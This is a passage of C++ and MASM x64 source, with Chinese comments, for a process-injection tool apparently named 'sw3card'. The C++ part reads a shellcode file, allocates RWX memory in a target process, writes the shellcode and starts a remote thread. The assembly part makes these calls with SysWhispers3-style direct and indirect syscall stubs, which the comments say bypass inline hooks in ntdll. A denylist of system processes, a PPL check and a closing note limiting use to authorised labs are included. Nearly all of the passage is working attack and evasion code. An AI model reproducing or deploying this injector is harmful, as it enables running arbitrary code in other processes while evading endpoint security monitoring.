        if (c != '\\') { out += c; continue; }
        if (pos >= t.size()) return false;
        const char e = t[pos++];
        switch (e) {
            case '"': out += '"'; break; case '\\': out += '\\'; break;
            case '/': out += '/'; break;  case 'b': out += '\b'; break;
            case 'f': out += '\f'; break; case 'n': out += '\n'; break;
            case 'r': out += '\r'; break; case 't': out += '\t'; break;
            default: return false;  // 拒绝 \u 与未知转义
        }
    }
    return false;
}
// 扁平对象：只收字符串/整数值；拒绝 BOM、非 UTF-8、重复键、嵌套、浮点与尾随内容。
bool parse_flat_json(const std::string& t, std::map<std::string, std::string>& kv) {
    if (t.size() > kMaxConfigBytes || t.size() < 2) return false;
    if (t[0] == '\xEF' && t[1] == '\xBB' && t[2] == '\xBF') return false;
    if (!valid_utf8(t)) return false;
    auto ws = [&](size_t& p) { while (p < t.size() && std::isspace(static_cast<unsigned char>(t[p]))) ++p; };
    size_t p = 0; ws(p);
    if (t[p++] != '{') return false;
    ws(p);
    if (p < t.size() && t[p] == '}') { ws(++p); return p == t.size(); }
    while (true) {
        std::string key, val;
        if (!parse_json_string(t, p, key)) return false;
        ws(p); if (t[p++] != ':') return false;
        ws(p); if (p >= t.size()) return false;
        if (t[p] == '"') {
            if (!parse_json_string(t, p, val)) return false;
        } else if (t[p] == '-' || std::isdigit(static_cast<unsigned char>(t[p]))) {
            const size_t start = p;
            if (t[p] == '-') ++p;
            if (p >= t.size() || !std::isdigit(static_cast<unsigned char>(t[p]))) return false;
            while (p < t.size() && std::isdigit(static_cast<unsigned char>(t[p]))) ++p;
            val = t.substr(start, p - start);
        } else return false;
        if (!kv.emplace(key, val).second) return false;  // 重复键
        ws(p);
        if (p >= t.size()) return false;
        if (t[p] == ',') { ++p; ws(p); continue; }
        if (t[p] == '}') { ++p; break; }
        return false;
    }
    ws(p); return p == t.size();
}
bool parse_u32_decimal(const std::string& s, uint32_t& out) {
    if (s.empty() || s.size() > 10) return false;
    uint64_t v = 0;
    for (char c : s) {
        if (!std::isdigit(static_cast<unsigned char>(c))) return false;
        v = v * 10 + static_cast<uint32_t>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<uint32_t>(v); return true;
}
struct Config {
    uint32_t pid = CSKF_TARGET_PID_DEFAULT, wait_ms = CSKF_WAIT_MS_DEFAULT;
    std::wstring shellcode;
    std::string log_level = CSKF_LOG_LEVEL_DEFAULT, mode = "direct";
    bool selftest = false;
};
const char* kUsage =
    "sw3card [--config <file>] [--pid <uint32>] [--shellcode <file>] "
    "[--log-level DEBUG|INFO|WARN|ERROR] [--mode direct|indirect] "
    "[--wait-ms 100..600000] [--selftest] [--help]\n";
// 返回 0=配置可用，-1=已处理 --help，其余=D02 退出码。
int load_config(int argc, wchar_t** argv, Config& cfg) {
    std::wstring cli_cfg, cli_pid, cli_stub, cli_level, cli_mode, cli_wait;
    bool cfg_explicit = false;
    for (int i = 1; i < argc; ++i) {
        const std::wstring a = argv[i];
        if (a == L"--help") return -1;
        if (a == L"--selftest") { cfg.selftest = true; continue; }
        std::wstring* dst = nullptr;
        if (a == L"--config") { dst = &cli_cfg; cfg_explicit = true; }
        else if (a == L"--pid") dst = &cli_pid;
        else if (a == L"--shellcode") dst = &cli_stub;
        else if (a == L"--log-level") dst = &cli_level;
        else if (a == L"--mode") dst = &cli_mode;
        else if (a == L"--wait-ms") dst = &cli_wait;
        else {
            emit_log("ERROR", "fatal", 1, "unknown option", err_code("E_ARG", a.size() ? "bad argument" : "empty"));
            return 1;
        }
        if (i + 1 >= argc) {
            emit_log("ERROR", "fatal", 1, "missing option value", err_code("E_ARG", "missing value"));
            return 1;
        }
        *dst = argv[++i];
    }
    emit_log("DEBUG", "config.load", 0, "merging cli > env > json > compile defaults");
    // 入口路径：--config > CSKF_CONFIG > 编译默认；默认文件不存在时跳过文件层。
    std::wstring path = cli_cfg;
    if (path.empty()) path = _wgetenv(L"CSKF_CONFIG") ? std::wstring(_wgetenv(L"CSKF_CONFIG")) : std::wstring();
    if (path.empty()) {
        std::string def;
        if (!utf8_to_wide(CSKF_CONFIG_DEFAULT, def)) return 1;
        path = def;
    } else cfg_explicit = true;
    if (path.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "config path too long", err_code("E_ARG", "path > 260"));
        return 1;
    }
    std::map<std::string, std::string> json_kv;
    {
        std::ifstream f(path.c_str(), std::ios::binary);
        if (f) {
            const std::string raw((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (!parse_flat_json(raw, json_kv)) {
                emit_log("ERROR", "fatal", 3, "invalid json config", err_code("E_JSON", "parse failed"));
                return 3;
            }
            for (const auto& kv : json_kv) {
                if (kv.first != "target_pid" && kv.first != "shellcode_file" &&
                    kv.first != "log_level" && kv.first != "wait_ms") {
                    if (g_unknown_warned++ == 0)
                        emit_log("WARN", "config.unknown", 0, "unknown fields ignored: count>=1");
                }
            }
        } else if (cfg_explicit) {
            emit_log("ERROR", "fatal", 1, "explicit config unreadable", err_code("E_ARG", "config missing"));
            return 1;
        }
    }
    auto merge_str = [&](const std::wstring& cli, const char* env, const char* key, const char* def) {
        std::string u8;
        if (!cli.empty() && wide_to_utf8(cli, u8)) return u8;
        u8 = get_env_u8(env);
        if (!u8.empty()) return u8;
        auto it = json_kv.find(key);
        return (it != json_kv.end()) ? it->second : std::string(def);
    };
    auto merge_u32 = [&](const std::wstring& cli, const char* env, const char* key,
                         uint32_t def, uint32_t& dst, const char* field) -> int {
        std::string raw; int src = 0;
        if (!cli.empty() && wide_to_utf8(cli, raw)) src = 1;
        else if (!(raw = get_env_u8(env)).empty()) src = 2;
        else {
            auto it = json_kv.find(key);
            if (it == json_kv.end()) { dst = def; return 0; }
            raw = it->second; src = 3;
        }
        uint32_t v = 0;
        if (!parse_u32_decimal(raw, v)) {
            const char* code = (src == 1) ? "E_ARG" : "E_VERIFY";
            emit_log("ERROR", "fatal", (src == 1) ? 1 : 3,
                     std::string("invalid numeric value for ") + field, err_code(code, field));
            return (src == 1) ? 1 : 3;
        }
        dst = v; return 0;
    };
    int rc = merge_u32(cli_pid, "CSKF_TARGET_PID", "target_pid", CSKF_TARGET_PID_DEFAULT, cfg.pid, "target_pid");
    if (rc) return rc;
    rc = merge_u32(cli_wait, "CSKF_WAIT_MS", "wait_ms", CSKF_WAIT_MS_DEFAULT, cfg.wait_ms, "wait_ms");
    if (rc) return rc;
    const std::string stub_u8 = merge_str(cli_stub, "CSKF_SHELLCODE_FILE",
                                          "shellcode_file", CSKF_SHELLCODE_FILE_DEFAULT);
    if (stub_u8.empty() || stub_u8.size() > kMaxPathChars || !utf8_to_wide(stub_u8, cfg.shellcode)) {
        emit_log("ERROR", "fatal", 1, "invalid shellcode path", err_code("E_ARG", "path > 260 or invalid utf8"));
        return 1;
    }
    cfg.log_level = merge_str(cli_level, "CSKF_LOG_LEVEL", "log_level", CSKF_LOG_LEVEL_DEFAULT);
    cfg.mode = merge_str(cli_mode, "", "", "direct");
    g_log_level = cfg.log_level;
    if (level_rank(cfg.log_level) < 0 || (cfg.mode != "direct" && cfg.mode != "indirect") ||
        cfg.pid == 0 || cfg.pid == 4 || cfg.pid == GetCurrentProcessId() ||
        cfg.wait_ms < 100 || cfg.wait_ms > 600000) {
        emit_log("ERROR", "fatal", 1, "parameter or guardrail check failed", err_code("E_ARG", "config"));
        return 1;
    }
    emit_log("INFO", "config.loaded", 0,
             "config loaded: pid=" + std::to_string(cfg.pid) + " mode=" + cfg.mode +
             " wait_ms=" + std::to_string(cfg.wait_ms) + " log_level=" + cfg.log_level);
    return 0;
}
bool read_payload(const std::wstring& path, std::vector<BYTE>& out) {
    std::ifstream f(path.c_str(), std::ios::binary);
    if (!f) return false;
    std::vector<BYTE> v((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (v.empty() || v.size() > kMaxPayloadBytes) return false;
    out.swap(v); return true;
}
std::string hex_head(const std::vector<BYTE>& v) {
    std::string s; char b[4];
    for (size_t i = 0; i < std::min<size_t>(8, v.size()); ++i) {
        std::snprintf(b, sizeof(b), "%02X", unsigned(v[i])); s += b;
    }
    return s;
}
bool validate_ssns() {
    const DWORD v[3] = { SW3_SsnNtAllocateVirtualMemory,
                         SW3_SsnNtWriteVirtualMemory, SW3_SsnNtCreateThreadEx };
    for (DWORD x : v) {
        if (x == kInvalidSsn || x == 0 || x >= kSsnUpperBound) {
            emit_log("ERROR", "ssn.reject", 3,
                     "SSN not injected or out of range; supply /DSSN_*=<SSN> per target build",
                     err_code("E_VERIFY", "SSN sentinel or range"));
            return false;
        }
    }
    if (v[0] == v[1] || v[0] == v[2] || v[1] == v[2]) {  // 三个不同服务不可能同号
        emit_log("ERROR", "ssn.reject", 3, "duplicate SSN values", err_code("E_VERIFY", "SSN collision"));
        return false;
    }
    return true;
}
struct GateInfo { uintptr_t api_rva = 0; size_t syscall_offset = 0; bool clean = false, hooked = false; };
// 只读解析 ntdll!Nt* 目标桩自身的 0F 05 C3；校验 System32 路径与 MEM_IMAGE 页属性。
bool resolve_gate(const char* api_name, GateInfo& info) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    wchar_t dll_path[MAX_PATH]{};
    const DWORD len = GetModuleFileNameW(ntdll, dll_path, MAX_PATH);
    if (len == 0 || len >= MAX_PATH) return false;
    std::wstring lower(dll_path, len);
    std::transform(lower.begin(), lower.end(), lower.begin(), [](wchar_t c) {
        return static_cast<wchar_t>(std::towlower(c));
    });
    if (lower.size() < 20 || lower.compare(lower.size() - 20, 20, L"\\system32\\ntdll.dll") != 0)
        return false;  // 拒绝非 System32 的 ntdll（DLL 搜索顺序劫持防护）
    FARPROC api = GetProcAddress(ntdll, api_name);
    if (!api) return false;
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(reinterpret_cast<LPCVOID>(api), &mbi, sizeof(mbi)) != sizeof(mbi)) return false;
    if (mbi.Type != MEM_IMAGE || mbi.AllocationBase != static_cast<PVOID>(ntdll) ||
        (mbi.Protect != PAGE_EXECUTE_READ && mbi.Protect != PAGE_EXECUTE_READWRITE)) return false;
    const BYTE* p = reinterpret_cast<const BYTE*>(api);
    const uintptr_t start = reinterpret_cast<uintptr_t>(api);
    const uintptr_t end = reinterpret_cast<uintptr_t>(mbi.BaseAddress) + mbi.RegionSize;
    info.api_rva = start - reinterpret_cast<uintptr_t>(ntdll);
    info.clean = (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8);
    info.hooked = (p[0] == 0xE9);
    // Win10 TH2+ 常见 +0x12，早期 +0x8；仅在目标桩 +0x08..+0x40 内匹配 0F 05 C3。
    const size_t limit = static_cast<size_t>(std::min<uintptr_t>(start + 0x40, end) - start);
    for (size_t i = 0x08; i + 2 < limit; ++i)
        if (p[i] == 0x0F && p[i + 1] == 0x05 && p[i + 2] == 0xC3) {
            info.syscall_offset = i; return true;
        }
    return false;
}
bool set_gate(const char* api_name) {
    GateInfo g;
    if (!resolve_gate(api_name, g)) {
        emit_log("ERROR", "gate.reject", 3, std::string("ntdll gate unavailable: ") + api_name,
                 err_code("E_VERIFY", "no 0F 05 C3 in target stub"));
        return false;
    }
    char rva[24], off[8];
    std::snprintf(rva, sizeof(rva), "%llx", static_cast<unsigned long long>(g.api_rva));
    std::snprintf(off, sizeof(off), "%zx", g.syscall_offset);
    emit_log("INFO", "gate.resolved", 0,
             std::string("api=") + api_name + " rva=0x" + rva + " offset=0x" + off +
             " entry=" + (g.clean ? "clean" : g.hooked ? "hooked" : "other"));
    SW3_GateAddress = static_cast<QWORD>(
        reinterpret_cast<uintptr_t>(GetModuleHandleW(L"ntdll.dll")) + g.api_rva + g.syscall_offset);
    return true;
}
bool is_protected_process(HANDLE hProc) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    using Pfn = NTSTATUS (NTAPI *)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    auto fn = reinterpret_cast<Pfn>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    if (!fn) { emit_log("WARN", "protection.ok", 0, "guardrail query unavailable"); return false; }
    struct PsProtection { BYTE Level; BYTE Flags[3]; } prot{};
    ULONG retlen = 0;
    NTSTATUS st = fn(hProc, kProcessProtectionInformation, &prot, sizeof(prot), &retlen);
    return st >= 0 && retlen >= 1 && (prot.Level & 0x07u) != 0;  // Type != 0 即受保护/PPL
}
bool is_denylisted_image(HANDLE hProc) {
    wchar_t buf[MAX_PATH]{}; DWORD size = MAX_PATH;
    if (!QueryFullProcessImageNameW(hProc, 0, buf, &size)) return true;
    std::wstring lower(buf, size);
    std::transform(lower.begin(), lower.end(), lower.begin(), [](wchar_t c) {
        return static_cast<wchar_t>(std::towlower(c));
    });
    const size_t slash = lower.find_last_of(L"\\/");
    const std::wstring name = (slash == std::wstring::npos) ? lower : lower.substr(slash + 1);
    static const wchar_t* kDeny[] = {
        L"system", L"registry", L"memcompression", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe",
        L"svchost.exe", L"lsaiso.exe", L"dwm.exe"
    };
    for (const wchar_t* d : kDeny) if (name == d) return true;
    return false;
}
// NT_SUCCESS 为有符号 >= 0；把常见负 NTSTATUS 归入 D02 退出码与短码。
int classify_ntstatus(NTSTATUS st, std::string& code) {
    if (st >= 0) { code = "E_OK"; return 0; }
    switch (static_cast<uint32_t>(st)) {
        case 0xC0000022: code = "E_PERM"; return 4;      // STATUS_ACCESS_DENIED
        case 0xC000000D: case 0xC0000008:                // INVALID_PARAMETER / INVALID_HANDLE
        case 0x8000000D: case 0xC0000045:                // PARTIAL_COPY / INVALID_PAGE_PROTECTION
        case 0xC0000005: code = "E_VERIFY"; return 3;    // ACCESS_VIOLATION
        default: code = "E_INTERNAL"; return 2;          // NO_MEMORY / CONFLICTING_ADDRESSES 等
    }
}
std::string ntstatus_hex(NTSTATUS st) {
    char b[16]; std::snprintf(b, sizeof(b), "0x%08X", static_cast<uint32_t>(st)); return b;
}
int run(int argc, wchar_t** argv) {
    Config cfg;
    const int cr = load_config(argc, argv, cfg);
    if (cr == -1) { std::fputs(kUsage, stdout); return 0; }
    if (cr != 0) return cr;
    if (cfg.selftest) emit_log("INFO", "selftest.begin", 0, "selftest started (no target modification)");
    if (!validate_ssns()) return 3;
    emit_log("INFO", "payload.load", 0, "reading stub file");
    std::vector<BYTE> payload;
    if (!read_payload(cfg.shellcode, payload)) {
        const bool st_mode = cfg.selftest;
        emit_log("ERROR", "payload.load", st_mode ? 1 : 3, "stub missing, empty or >16MiB",
                 err_code(st_mode ? "E_NOT_FOUND" : "E_VERIFY", "stub file"));
        return st_mode ? 1 : 3;
    }
    emit_log("INFO", "payload.loaded", 0, "stub loaded: head=" + hex_head(payload),
             static_cast<int>(payload.size()));
    if (cfg.mode == "indirect" && (!set_gate("NtAllocateVirtualMemory") ||
                                   !set_gate("NtWriteVirtualMemory") ||
                                   !set_gate("NtCreateThreadEx"))) return 3;
    if (cfg.selftest) {
        emit_log("INFO", "selftest.ok", 0, "config, SSN, stub and gates verified; no syscall issued");
        std::printf("selftest ok: mode=%s pid=%llu stub_bytes=%zu ssn=(%u,%u,%u)\n",
                    cfg.mode.c_str(), static_cast<unsigned long long>(cfg.pid), payload.size(),
                    SW3_SsnNtAllocateVirtualMemory, SW3_SsnNtWriteVirtualMemory, SW3_SsnNtCreateThreadEx);
        return 0;
    }
    HANDLE hProc = OpenProcess(kProcAccess, FALSE, cfg.pid);
    if (!hProc) {
        const DWORD gle = GetLastError();
        const int rc = (gle == ERROR_ACCESS_DENIED) ? 4 : 2;
        emit_log("ERROR", "openprocess.fail", rc, "OpenProcess failed",
                 err_code(rc == 4 ? "E_PERM" : "E_INTERNAL", "gle=" + std::to_string(gle)));
        return rc;
    }
    emit_log("INFO", "openprocess.ok", 0,
             "process opened: pid=" + std::to_string(cfg.pid) + " access=0x43A");
    int exit_rc = 0;
    std::string short_code = "E_OK";
    PVOID base = nullptr;
    bool allocated = false, region_kept = false;
    do {
        if (is_denylisted_image(hProc) || is_protected_process(hProc)) {
            emit_log("ERROR", "target.reject", 3, "system-critical or protected/PPL target rejected",
                     err_code("E_VERIFY", "target guardrail"));
            exit_rc = 3; break;
        }
        emit_log("INFO", "protection.ok", 0, "target guardrails passed");
        USHORT pm = 0, nm = 0, spm = 0, snm = 0;
        if (!IsWow64Process2(hProc, &pm, &nm) || !IsWow64Process2(GetCurrentProcess(), &spm, &snm)) {
            emit_log("ERROR", "arch.fail", 2, "IsWow64Process2 failed", err_code("E_INTERNAL", "arch"));
            exit_rc = 2; break;
        }
        if (nm != IMAGE_FILE_MACHINE_AMD64 || snm != IMAGE_FILE_MACHINE_AMD64 ||
            pm != IMAGE_FILE_MACHINE_AMD64 || spm != IMAGE_FILE_MACHINE_AMD64) {
            emit_log("ERROR", "arch.fail", 3, "non-AMD64 or WOW64 target rejected",
                     err_code("E_VERIFY", "architecture mismatch"));
            exit_rc = 3; break;
        }
        emit_log("INFO", "arch.ok", 0, "injector and target are both native AMD64");
        using PfnAlloc = NTSTATUS (NTAPI *)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
        using PfnWrite = NTSTATUS (NTAPI *)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
        using PfnThread = NTSTATUS (NTAPI *)(PHANDLE, ACCESS_MASK, PVOID, HANDLE,
                                             PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
        const bool ind = (cfg.mode == "indirect");
        PfnAlloc p_alloc = ind ? &SW3_NtAllocateVirtualMemory_Indirect : &SW3_NtAllocateVirtualMemory;
        PfnWrite p_write = ind ? &SW3_NtWriteVirtualMemory_Indirect : &SW3_NtWriteVirtualMemory;
        PfnThread p_thread = ind ? &SW3_NtCreateThreadEx_Indirect : &SW3_NtCreateThreadEx;
        // 步骤 1：NtAllocateVirtualMemory（6 参数）。
        // rcx=ProcessHandle, rdx=&base, r8=ZeroBits(0), r9=&size,
        // [rsp+0x28]=MEM_COMMIT|MEM_RESERVE(0x3000), [rsp+0x30]=PAGE_EXECUTE_READWRITE(0x40)
        SIZE_T size = payload.size(), written = 0;
        if (ind && !set_gate("NtAllocateVirtualMemory")) { exit_rc = 3; short_code = "E_VERIFY"; break; }
        const int64_t t0 = static_cast<int64_t>(GetTickCount64());
        NTSTATUS st = p_alloc(hProc, &base, 0, &size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        const int64_t dt = static_cast<int64_t>(GetTickCount64()) - t0;
        if (st < 0 || !base) {
            exit_rc = (st < 0) ? classify_ntstatus(st, short_code) : 2;
            if (st >= 0) short_code = "E_INTERNAL";
            emit_log("ERROR", "alloc.fail", exit_rc,
                     "NtAllocateVirtualMemory failed: ntstatus=" + ntstatus_hex(st),
                     err_code(short_code.c_str(), "alloc"), -1, dt);
            base = nullptr; break;
        }
        allocated = true;
        emit_log("INFO", "alloc.ok", 0,
                 "NtAllocateVirtualMemory: ntstatus=" + ntstatus_hex(st) +
                 " region_size=" + std::to_string(size) + " protect=0x40", -1, dt);
        // 步骤 2：NtWriteVirtualMemory（5 参数）。
        // rcx=ProcessHandle, rdx=base, r8=payload.data(), r9=payload.size(), [rsp+0x28]=&written
        if (ind && !set_gate("NtWriteVirtualMemory")) { exit_rc = 3; short_code = "E_VERIFY"; break; }
        st = p_write(hProc, base, const_cast<BYTE*>(payload.data()), payload.size(), &written);
        if (st < 0 || written != payload.size()) {
            exit_rc = (st < 0) ? classify_ntstatus(st, short_code) : 3;
            if (st >= 0) short_code = "E_VERIFY";
            emit_log("ERROR", "write.fail", exit_rc,
                     "NtWriteVirtualMemory failed: ntstatus=" + ntstatus_hex(st) +
                     " written=" + std::to_string(written),
                     err_code(short_code.c_str(), "write or short write"), static_cast<int>(written));
            break;
        }
        emit_log("INFO", "write.ok", 0,
                 "NtWriteVirtualMemory: ntstatus=" + ntstatus_hex(st) +
                 " written=" + std::to_string(written), static_cast<int>(written));
        // 步骤 3：NtCreateThreadEx（11 参数，栈参数自 [rsp+0x28] 起）。
        // StartRoutine 与 Argument 均为 base；CreateFlags=0 不挂起；默认栈与属性列表。
        HANDLE hThread = nullptr;
        if (ind && !set_gate("NtCreateThreadEx")) { exit_rc = 3; short_code = "E_VERIFY"; break; }
        st = p_thread(&hThread, kThrAllAccess, nullptr, hProc, base, base, 0, 0, 0, 0, nullptr);
        if (st < 0 || !hThread) {
            exit_rc = (st < 0) ? classify_ntstatus(st, short_code) : 2;
            if (st >= 0) short_code = "E_INTERNAL";
            emit_log("ERROR", "thread.create_fail", exit_rc,
                     "NtCreateThreadEx failed: ntstatus=" + ntstatus_hex(st),
                     err_code(short_code.c_str(), "create thread"));
            break;
        }
        emit_log("INFO", "thread.created", 0,
                 "NtCreateThreadEx: ntstatus=" + ntstatus_hex(st) + " create_flags=0x0");
        // 限时等待而非 INFINITE；超时保留远程页，避免释放仍在执行的代码。
        emit_log("INFO", "thread.wait", 0, "waiting for remote thread: ms=" + std::to_string(cfg.wait_ms));
        const DWORD w = WaitForSingleObject(hThread, cfg.wait_ms);
        if (w == WAIT_TIMEOUT || w == WAIT_FAILED) {
            exit_rc = 2; short_code = "E_TIMEOUT"; region_kept = true;
            emit_log("ERROR", "thread.timeout", 2, "remote thread did not exit in time; region kept",
                     err_code("E_TIMEOUT", "wait=" + std::to_string(w)));
            CloseHandle(hThread); break;
        }
        DWORD code = 0;
        if (!GetExitCodeThread(hThread, &code) || code == STILL_ACTIVE) {
            exit_rc = 2; short_code = "E_INTERNAL";
            emit_log("ERROR", "thread.exit_abnormal", 2, "exit code unavailable",
                     err_code("E_INTERNAL", "GetExitCodeThread"));
            CloseHandle(hThread); break;
        }
        if (code != 0) {
            exit_rc = 3; short_code = "E_VERIFY";
            emit_log("ERROR", "thread.exit_abnormal", 3, "stub exit code != 0: check SSN and ABI",
                     err_code("E_VERIFY", "code=" + std::to_string(code)));
        } else emit_log("INFO", "thread.exited", 0, "remote thread exited: code=0x0");
        CloseHandle(hThread);
    } while (false);
    // 仅确认线程已结束后释放远程页；清理走 Win32，避免增加第 4 个 SSN。
    if (allocated && !region_kept) {
        if (!VirtualFreeEx(hProc, base, 0, MEM_RELEASE))
            emit_log("WARN", "cleanup.skip", 0,
                     "VirtualFreeEx failed: gle=" + std::to_string(GetLastError()));
        else emit_log("INFO", "cleanup.freed", 0, "remote region released");
    }
    CloseHandle(hProc);
    if (exit_rc != 0) emit_log("ERROR", "fatal", exit_rc, "run failed", short_code);
    return exit_rc;
}
}  // namespace
int wmain(int argc, wchar_t** argv) { return run(argc, argv); }
```
```asm
; sw3stubs.asm — R-C2X-33：SysWhispers3 风格直接/间接系统调用桩（MASM x64, ml64）
; 汇编桩模板（清洗后的语义）：
;   直接：mov r10, rcx ; mov eax, <SSN> ; syscall ; ret
;   间接：mov r10, rcx ; mov eax, <SSN> ; mov r11, [rip+SW3_GateAddress] ; jmp r11
; <SSN> 由构建命令 /DSSN_NTALLOCATEVIRTUALMEMORY=<SSN> 等分别注入；未注入为 0xFFFFFFFF 哨兵。
; 栈约定：进入桩时 [rsp]=调用方返回地址、[rsp+0x28]=第 5 个参数，桩不改变 rsp。
; 注意：MSVC x64 不支持 __asm 内联汇编，也不支持裸函数内写内联汇编，故独立成 .asm 由 ml64 汇编。
IFNDEF SSN_NTALLOCATEVIRTUALMEMORY
SSN_NTALLOCATEVIRTUALMEMORY EQU 0FFFFFFFFh
ENDIF
IFNDEF SSN_NTWRITEVIRTUALMEMORY
SSN_NTWRITEVIRTUALMEMORY EQU 0FFFFFFFFh
ENDIF
IFNDEF SSN_NTCREATETHREADEX
SSN_NTCREATETHREADEX EQU 0FFFFFFFFh
ENDIF
.data
; 导出给 C++ 做启动校验：若仍是 0FFFFFFFFh 说明构建时未注入 <SSN>，拒绝执行。
PUBLIC SW3_SsnNtAllocateVirtualMemory
SW3_SsnNtAllocateVirtualMemory DWORD SSN_NTALLOCATEVIRTUALMEMORY
PUBLIC SW3_SsnNtWriteVirtualMemory
SW3_SsnNtWriteVirtualMemory DWORD SSN_NTWRITEVIRTUALMEMORY
PUBLIC SW3_SsnNtCreateThreadEx
SW3_SsnNtCreateThreadEx DWORD SSN_NTCREATETHREADEX
; 间接模式的目标 ntdll!Nt* 内 syscall;ret 地址；单线程全局槽，每次调用前由 C++ 写入。
PUBLIC SW3_GateAddress
SW3_GateAddress QWORD 0
.code
; 直接模式 1：NTSTATUS NTAPI SW3_NtAllocateVirtualMemory(
;   HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
;   PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)
; 6 参数：rcx/rdx/r8/r9 + [rsp+0x28]=AllocationType(0x3000) + [rsp+0x30]=Protect(0x40)
PUBLIC SW3_NtAllocateVirtualMemory
SW3_NtAllocateVirtualMemory PROC
    mov r10, rcx                          ; 参数1 ProcessHandle → r10；syscall 会破坏 rcx
    mov eax, SSN_NTALLOCATEVIRTUALMEMORY  ; <SSN> 编译期注入；KiServiceTable 下标 → eax
    syscall                               ; 直接：RIP 在本模块 .text，不经过 ntdll 桩入口
    ret                                   ; NTSTATUS 由 eax 返回；rsp 未改，调用方清栈参数
SW3_NtAllocateVirtualMemory ENDP
; 直接模式 2：NTSTATUS NTAPI SW3_NtWriteVirtualMemory(
;   HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
;   SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten)
; 5 参数：rcx/rdx/r8/r9 + [rsp+0x28]=NumberOfBytesWritten（指针，不为 nullptr）
PUBLIC SW3_NtWriteVirtualMemory
SW3_NtWriteVirtualMemory PROC
    mov r10, rcx                          ; 参数1 ProcessHandle → r10
    mov eax, SSN_NTWRITEVIRTUALMEMORY     ; <SSN> 编译期注入
    syscall                               ; 失败常见 STATUS_PARTIAL_COPY / ACCESS_DENIED
    ret                                   ; 短写时 eax 可为 STATUS_SUCCESS，C++ 另核对 written
SW3_NtWriteVirtualMemory ENDP
; 直接模式 3：NTSTATUS NTAPI SW3_NtCreateThreadEx(
;   PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PVOID ObjectAttributes,
;   HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument, ULONG CreateFlags,
;   SIZE_T ZeroBits, SIZE_T StackSize, SIZE_T MaximumStackSize, PVOID AttributeList)
; 11 参数：rcx/rdx/r8/r9 + [rsp+0x28]..[rsp+0x58] 共 7 个 8 字节栈参数
PUBLIC SW3_NtCreateThreadEx
SW3_NtCreateThreadEx PROC
    mov r10, rcx                          ; 参数1 ThreadHandle(输出指针) → r10
    mov eax, SSN_NTCREATETHREADEX         ; <SSN> 编译期注入；Win10/11 各 build 差异最大
    syscall                               ; 直接：内核回调/ETW-TI 仍可见线程创建
    ret                                   ; STATUS_INVALID_PARAMETER 常见于 10 参数旧原型栈错位
SW3_NtCreateThreadEx ENDP
; 间接模式 1：跳过 ntdll!NtAllocateVirtualMemory 入口 inline hook，
; jmp 到目标桩内 syscall;ret（C++ 已校验 0F 05 C3 与 MEM_IMAGE）。
; jmp 不压栈：[rsp] 与 [rsp+0x28] 与正常 call ntdll!Nt* 完全一致。
PUBLIC SW3_NtAllocateVirtualMemory_Indirect
SW3_NtAllocateVirtualMemory_Indirect PROC
    mov r10, rcx                          ; 参数1 → r10
    mov eax, SSN_NTALLOCATEVIRTUALMEMORY  ; <SSN> 编译期注入
    mov r11, qword ptr [rip + SW3_GateAddress] ; 载入目标 ntdll 桩内 syscall;ret 地址
    test r11, r11                         ; gate 为 0 时不跳空指针
    jz SW3_Alloc_NoGate
    jmp r11                               ; RIP 在 ntdll；内核返回 RIP 亦在 ntdll
SW3_Alloc_NoGate:
    mov eax, 0C000000Dh                   ; STATUS_INVALID_PARAMETER：未进入内核
    ret
SW3_NtAllocateVirtualMemory_Indirect ENDP
; 间接模式 2：NtWriteVirtualMemory 的 jumper 桩（参数与直接模式 2 相同）
PUBLIC SW3_NtWriteVirtualMemory_Indirect
SW3_NtWriteVirtualMemory_Indirect PROC
    mov r10, rcx
    mov eax, SSN_NTWRITEVIRTUALMEMORY
    mov r11, qword ptr [rip + SW3_GateAddress]
    test r11, r11
    jz SW3_Write_NoGate
    jmp r11                               ; 绕过桩入口 inline hook；不绕过内核写入遥测
SW3_Write_NoGate:
    mov eax, 0C000000Dh                   ; STATUS_INVALID_PARAMETER
    ret
SW3_NtWriteVirtualMemory_Indirect ENDP
; 间接模式 3：NtCreateThreadEx 的 jumper 桩（11 参数，栈布局与直接模式 3 相同）
PUBLIC SW3_NtCreateThreadEx_Indirect
SW3_NtCreateThreadEx_Indirect PROC
    mov r10, rcx
    mov eax, SSN_NTCREATETHREADEX
    mov r11, qword ptr [rip + SW3_GateAddress]
    test r11, r11
    jz SW3_Thread_NoGate
    jmp r11                               ; RIP 在 ntdll，但 eax 的 SSN 仍由本模块注入
SW3_Thread_NoGate:
    mov eax, 0C000000Dh                   ; STATUS_INVALID_PARAMETER
    ret
SW3_NtCreateThreadEx_Indirect ENDP
END
```
  条件：仅在已授权隔离靶场、自有测试虚拟机或自建测试进程内使用；先用 `--selftest` 核对 `<SSN>` 哨兵、桩文件与三个 gate，再用自备无害桩（如 `31 C0 C3`）验证；不得对系统关键进程、PPL/受保护进程、第三方进程或生产主机运行；三个 `<SSN>` 必须按目标 Windows build 分别核对，多线程并发调用不受支持。
